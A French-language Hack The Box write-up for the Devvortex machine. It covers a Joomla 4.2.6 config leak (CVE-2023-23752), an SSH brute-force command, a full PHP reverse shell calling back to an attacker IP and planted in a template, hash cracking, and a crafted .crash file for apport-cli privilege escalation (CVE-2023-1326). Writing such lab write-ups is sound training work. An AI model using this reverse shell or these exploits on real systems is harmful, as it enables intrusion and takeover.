---
layout: post
title: "HTB Devvortex Write-up"
date: 2026-12-10
description: "Walkthrough de la machine Devvortex : fuite d'infos non authentifiée Joomla 4.2.6, RCE via l'éditeur de template, craquage de hash bcrypt, et privesc via une règle sudo apport-cli vulnérable."
tags: [htb, writeup, linux, joomla, privesc]
categories: [Write-ups]
writeup_id: htb-devvortex
writeup_platform: Hack The Box
writeup_title: Devvortex
writeup_language: fr
writeup_difficulty: Easy
writeup_image: assets/img/devvortex-writeups/00-htb-machine-card.png
giscus_comments: true
related_posts: false
---

Author : https://profile.hackthebox.com/profile/019c56c9-a8f8-721d-ad7b-fd7b3dd2f9de?utm_medium=copy_url

Machine_Url : https://app.hackthebox.com/machines/Devvortex

{% include figure.liquid path="assets/img/devvortex-writeups/00-htb-machine-card.png" class="img-fluid rounded z-depth-1" %}

une fois qu'on a l'url de la machine on peut démarrer la reconnaissance de base avec nmap

{% include figure.liquid path="assets/img/devvortex-writeups/01-nmap.png" class="img-fluid rounded z-depth-1" %}

ce qu'on sait ici :

- le système d'exploitation du serveur cible est linux
- le port ssh 22 est ouvert
- le port http 80 est ouvert aussi
- le nom de domaine de l'hôte est devvortex.htb

on peut commencer l'investigation sur le port http (le ssh ne nous donnera rien d'utile ici) :

le front end du site

{% include figure.liquid path="assets/img/devvortex-writeups/02-frontend-main.png" class="img-fluid rounded z-depth-1" %}

on peut lancer diverses énumérations comme l'énumération manuelle, le bruteforce de répertoires, la découverte de vhost, un scan nuclei, juste pour avoir une idée de la surface d'attaque

{% include figure.liquid path="assets/img/devvortex-writeups/03-ffuf-vhost.png" class="img-fluid rounded z-depth-1" %}

on a trouvé un vhost : dev.devvortex.htb, ajoutons ce vhost dans le fichier /etc/hosts

le frontend ressemble à ça

{% include figure.liquid path="assets/img/devvortex-writeups/04-dev-vhost-frontend.png" class="img-fluid rounded z-depth-1" %}

scannons le site avec nuclei

{% include figure.liquid path="assets/img/devvortex-writeups/05-nuclei-scan.png" class="img-fluid rounded z-depth-1" %}

- on a la vuln terrapin : CVE-2023-48795 (mais on ne l'utilisera pas maintenant)
- on a la vuln CVE-2023-23752 qui affecte le serveur web du vhost cible
- on a la technologie qui fait tourner le site et sa version : Joomla 4.2.6

creusons la deuxième CVE qu'on a trouvée

## Joomla 4.2.6 est vulnérable à la CVE-2023-23752

Joomla 4.2.6 entre dans la plage affectée, Joomla 4.0.0 à 4.2.7. La faille est un contrôle d'accès incorrect qui peut permettre un accès non autorisé aux endpoints de services web et exposer des informations.

cette url http://dev.devvortex.htb/api/index.php/v1/config/application?public=true peut divulguer des informations sensibles sur la configuration de l'app ou quelque chose comme ça

en ouvrant l'url dans un navigateur j'ai trouvé ceci

{% include figure.liquid path="assets/img/devvortex-writeups/06-joomla-config-leak.png" class="img-fluid rounded z-depth-1" %}

un utilisateur potentiel et un mot de passe potentiel pour le serveur, essayons-les sur le serveur ssh : lewis:P4ntherg0t1n5r3c0n##

{% include figure.liquid path="assets/img/devvortex-writeups/07-ssh-lewis-fail.png" class="img-fluid rounded z-depth-1" %}

les creds ne fonctionnent pas donc on va essayer une attaque par bruteforce avec hydra sur l'hôte cible en utilisant le mot de passe trouvé :

```bash
hydra -L /usr/share/wordlists/rockyou.txt -p 'P4ntherg0t1n5r3c0n##' ssh://$ip
```

en parallèle je vais essayer de me connecter sur l'endpoint admin avec les creds trouvés

{% include figure.liquid path="assets/img/devvortex-writeups/08-joomla-admin-dashboard.png" class="img-fluid rounded z-depth-1" %}

on a une session avec ces creds, énumérons le serveur

{% include figure.liquid path="assets/img/devvortex-writeups/09-joomla-users-list.png" class="img-fluid rounded z-depth-1" %}

sur le panel des utilisateurs on a trouvé un autre utilisateur : logan

essayons ça sur le port ssh : logan:P4ntherg0t1n5r3c0n##

{% include figure.liquid path="assets/img/devvortex-writeups/10-ssh-logan-fail.png" class="img-fluid rounded z-depth-1" %}

la connexion a échoué

NB : on est admin sur le serveur web

ici je pense qu'on doit uploader un shell pour l'exécuter et obtenir le shell

{% include figure.liquid path="assets/img/devvortex-writeups/11-system-dashboard-scheduled-tasks.png" class="img-fluid rounded z-depth-1" %}

je vais générer un reverse-shell en php (joomla n'exécute que les fichiers php comme code) via la get request

{% include figure.liquid path="assets/img/devvortex-writeups/12-get-request-task-type.png" class="img-fluid rounded z-depth-1" %}

```php
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP. Comments stripped
// to slim it down. RE: https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
set_time_limit (0);
$VERSION = "1.0";
$ip = '10.10.14.171';
$port = 8000;
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; sh -i';
$daemon = 0;
$debug = 0;

if (function_exists('pcntl_fork')) {
    $pid = pcntl_fork();

    if ($pid == -1) {
        printit("ERROR: Can't fork");
        exit(1);
    }

    if ($pid) {
        exit(0);  // Parent exits
    }
    if (posix_setsid() == -1) {
        printit("Error: Can't setsid()");
        exit(1);
    }

    $daemon = 1;
} else {
    printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

chdir("/");

umask(0);

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
    printit("$errstr ($errno)");
    exit(1);
}

$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
    printit("ERROR: Can't spawn shell");
    exit(1);
}

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
    if (feof($sock)) {
        printit("ERROR: Shell connection terminated");
        break;
    }

    if (feof($pipes[1])) {
        printit("ERROR: Shell process terminated");
        break;
    }

    $read_a = array($sock, $pipes[1], $pipes[2]);
    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

    if (in_array($sock, $read_a)) {
        if ($debug) printit("SOCK READ");
        $input = fread($sock, $chunk_size);
        if ($debug) printit("SOCK: $input");
        fwrite($pipes[0], $input);
    }

    if (in_array($pipes[1], $read_a)) {
        if ($debug) printit("STDOUT READ");
        $input = fread($pipes[1], $chunk_size);
        if ($debug) printit("STDOUT: $input");
        fwrite($sock, $input);
    }

    if (in_array($pipes[2], $read_a)) {
        if ($debug) printit("STDERR READ");
        $input = fread($pipes[2], $chunk_size);
        if ($debug) printit("STDERR: $input");
        fwrite($sock, $input);
    }
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

function printit ($string) {
    if (!$daemon) {
        print "$string\n";
    }
}
?>
```

le fichier php est prêt, maintenant on doit démarrer un listener avec le port de l'attaquant dans le fichier resverse-shell.php

une fois le fichier créé et le listener up, on va démarrer un serveur web python où on peut récupérer le fichier reverse-shell

{% include figure.liquid path="assets/img/devvortex-writeups/13-python-http-server.png" class="img-fluid rounded z-depth-1" %}

on n'a rien

le but de ce processus était d'exécuter un fichier .php distant par l'interpréteur php de joomla mais le processus a échoué

je pense que ça a échoué parce que joomla récupère juste un fichier qui a un interpréteur .php et sans cette dépendance si l'exécution avait réussi on aurait un shell de notre propre système, donc je vais prioriser un système où le fichier cible (reverse-shell) est sur le serveur ip cible

{% include figure.liquid path="assets/img/devvortex-writeups/14-get-request-task-config.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/15-scheduled-tasks-table.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/16-nc-listener.png" class="img-fluid rounded z-depth-1" %}

JOOMLA est un CMS comme wordpress et une des façons dont un attaquant obtient un shell c'est en injectant du code dans un template utilisateur, donc essayons ça

{% include figure.liquid path="assets/img/devvortex-writeups/17-system-menu-templates.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/18-templates-atum-list.png" class="img-fluid rounded z-depth-1" %}

voici tous les fichiers du template pour le frontend admin, on peut modifier le contenu du fichier qui s'y trouve

essayons d'injecter notre shell dans le fichier error.php

{% include figure.liquid path="assets/img/devvortex-writeups/19-atum-template-files.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/20-error-php-editor.png" class="img-fluid rounded z-depth-1" %}

l'url cible pour lancer le revshell .php sera : http://dev.devvortex.htb/administrator/templates/atum/error.php

{% include figure.liquid path="assets/img/devvortex-writeups/21-reverse-shell-obtained.png" class="img-fluid rounded z-depth-1" %}

on a le shell, stabilisons-le maintenant

avant on doit savoir quelle version de python est sur le système cible avec

```bash
which python
which python2
which python3
```

{% include figure.liquid path="assets/img/devvortex-writeups/22-which-python3.png" class="img-fluid rounded z-depth-1" %}

on a python3 sur l'hôte donc la commande sera

```bash
python3 -c "import pty ; pty.spawn('/bin/bash')"
```

{% include figure.liquid path="assets/img/devvortex-writeups/23-pty-spawn.png" class="img-fluid rounded z-depth-1" %}

on s'est connecté en tant qu'utilisateur puma sur le système cible

mais la stabilisation n'est pas encore terminée, maintenant on doit appuyer sur la touche `Ctrl + Z` et après ça lancer `stty raw -echo; fg`

{% include figure.liquid path="assets/img/devvortex-writeups/24-shell-stabilized.png" class="img-fluid rounded z-depth-1" %}

maintenant on a un shell stable

trouvons quel utilisateur a un accès shell à l'hôte

```bash
grep bash /etc/passwd
```

{% include figure.liquid path="assets/img/devvortex-writeups/25-grep-bash-passwd.png" class="img-fluid rounded z-depth-1" %}

sur l'hôte on a en tant que root :

- logan
- root

sur l'endpoint dev.devvortex j'ai trouvé ce fichier

{% include figure.liquid path="assets/img/devvortex-writeups/26-ls-dev-devvortex-dir.png" class="img-fluid rounded z-depth-1" %}

regardons dedans

{% include figure.liquid path="assets/img/devvortex-writeups/27-configuration-php.png" class="img-fluid rounded z-depth-1" %}

on a une base de données appelée joom qui utilise les creds trouvés

essayons de nous y connecter :

```bash
mysql -u lewis -pP4ntherg0t1n5r3c0n## joomla
```

{% include figure.liquid path="assets/img/devvortex-writeups/28-mysql-connected.png" class="img-fluid rounded z-depth-1" %}

on est connecté, notre but maintenant est de récupérer le hash de l'utilisateur logan et d'essayer de le décoder, puis d'utiliser le mot de passe déchiffré pour se connecter en tant que lui

maintenant on doit découvrir toutes les tables qui sont dans la base de données avec la commande `show tables`

{% include figure.liquid path="assets/img/devvortex-writeups/29-show-tables.png" class="img-fluid rounded z-depth-1" %}

`notre table cible sera sd4fg_users`

affichons son contenu

{% include figure.liquid path="assets/img/devvortex-writeups/30-select-users-table.png" class="img-fluid rounded z-depth-1" %}

on a le hash de l'utilisateur logan, maintenant trouvons l'algorithme de hash et essayons de le casser

{% include figure.liquid path="assets/img/devvortex-writeups/31-hashcat-crack.png" class="img-fluid rounded z-depth-1" %}

le mot de passe de logan est : tequieromucho, essayons d'initier une connexion ssh avec cette information

{% include figure.liquid path="assets/img/devvortex-writeups/32-ssh-logan-success.png" class="img-fluid rounded z-depth-1" %}

on a la session, maintenant énumérons les permissions de l'utilisateur

{% include figure.liquid path="assets/img/devvortex-writeups/33-sudo-l.png" class="img-fluid rounded z-depth-1" %}

on a la permission sur l'hôte de lancer en root sans fournir de mot de passe /usr/bin/apport-cli, donc cherchons sur le web ou sur https://gtfobins.github.io/ si on peut exploiter ça pour obtenir un accès root

sur https://gtfobins.github.io/ je n'ai rien trouvé d'exploitable mais avec quelques recherches j'ai trouvé cette CVE-2023-1326, le POC se trouve ici https://github.com/diego-tella/CVE-2023-1326-PoC

## Description CVE-2023-1326

Une attaque d'élévation de privilèges a été trouvée dans apport-cli 2.26.0 et antérieur, similaire à la CVE-2023-26604. Si un système est spécialement configuré pour autoriser des utilisateurs non privilégiés à lancer sudo apport-cli, que less est configuré comme pager, et que la taille du terminal peut être définie : un attaquant local peut élever ses privilèges.

pour ça je vais juste utiliser un fichier avec une extension .crash contenant ceci

```python
ProblemType: Bug
ExecutablePath: /usr/bin/file-roller
Stacktrace:
None
CrashDB: {'impl': 'memory', 'crash_config': exec("""
import subprocess
payload_cmd = "pkill -9 apport; gnome-calculator"
subprocess.Popen(payload_cmd, shell=True)
""", {}) }
```

une fois fait je lance

```bash
sudo /usr/bin/apport-cli -c test.crash
```

{% include figure.liquid path="assets/img/devvortex-writeups/34-apport-cli-menu.png" class="img-fluid rounded z-depth-1" %}

maintenant on va choisir V et on devra lancer la commande !bash dans la fenêtre qui apparaîtra, une fois lancé on aura un shell root

{% include figure.liquid path="assets/img/devvortex-writeups/35-crashdb-bash-escape-1.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/36-crashdb-bash-escape-2.png" class="img-fluid rounded z-depth-1" %}

{% include figure.liquid path="assets/img/devvortex-writeups/37-root-shell.png" class="img-fluid rounded z-depth-1" %}

on est rooooot !!!!
</content>
